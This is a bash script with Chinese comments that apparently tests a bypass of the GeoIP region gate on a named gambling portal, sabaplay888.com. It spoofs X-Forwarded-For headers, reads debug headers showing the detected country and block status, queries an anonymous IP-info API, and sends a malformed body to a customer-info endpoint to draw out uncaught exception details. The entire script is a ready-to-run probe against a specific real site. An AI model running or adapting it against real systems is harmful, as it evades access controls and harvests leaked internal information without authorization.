#!/usr/bin/env bash
# SabaPlay 门户地域闸门(GeoIP) X-Forwarded-For 绕过验证脚本
# 用法: HOST=www.sabaplay888.com bash sabaplay_geoip_gate_bypass_xff.sh
set -u
HOST="${HOST:-www.sabaplay888.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36}"
BASE="https://${HOST}"

hdr() { grep -iE '^(HTTP/|location:|x-debug-|content-length:|content-type:)' ; }

echo "===== [1] 阴性对照: 不带 XFF ====="
curl -sS -D - -o /dev/null -A "$UA" "${BASE}/en" | hdr

echo; echo "===== [2] 阳性: XFF=1.32.0.1 (MY) ====="
curl -sS -D /tmp/_h -o /tmp/_b -A "$UA" -H 'X-Forwarded-For: 1.32.0.1' "${BASE}/en"
hdr < /tmp/_h
echo -n "title: "; grep -o '<title>[^<]*</title>' /tmp/_b | head -1
echo -n "size : "; wc -c < /tmp/_b

echo; echo "===== [3] 首值语义 ====="
for xff in "1.32.0.1, 8.8.8.8" "8.8.8.8, 1.32.0.1" "::1"; do
  printf '%-22s -> ' "$xff"
  curl -sS -D /tmp/_h -o /dev/null -A "$UA" -H "X-Forwarded-For: $xff" "${BASE}/en"
  printf '%s | country=%s | client=%s | blocked=%s\n' \
    "$(grep -oiE '^HTTP/[0-9.]+ [0-9]+' /tmp/_h | head -1)" \
    "$(grep -i '^x-debug-country-code:' /tmp/_h | tr -d '\r' | awk '{print $2}')" \
    "$(grep -i '^x-debug-client-ip:' /tmp/_h | tr -d '\r' | awk '{print $2}')" \
    "$(grep -i '^x-debug-is-blocked:' /tmp/_h | tr -d '\r' | awk '{print $2}')"
done

echo; echo "===== [4] 匿名只读 API: GetIpInfo 随 XFF 变化 ====="
curl -sS -A "$UA" -H 'X-Forwarded-For: 114.124.1.1' -H 'Content-Type: application/json' \
     -d '{}' "${BASE}/api/v2/OneWorks/GetIpInfo"; echo

echo; echo "===== [5] 信息泄露: 畸形 body 回显未捕获异常 ====="
curl -sS -D - -A "$UA" -H 'Content-Type: application/json' -d 'null' \
     "${BASE}/api/v2/SabaPlayLobby/GetCustInfo" | head -30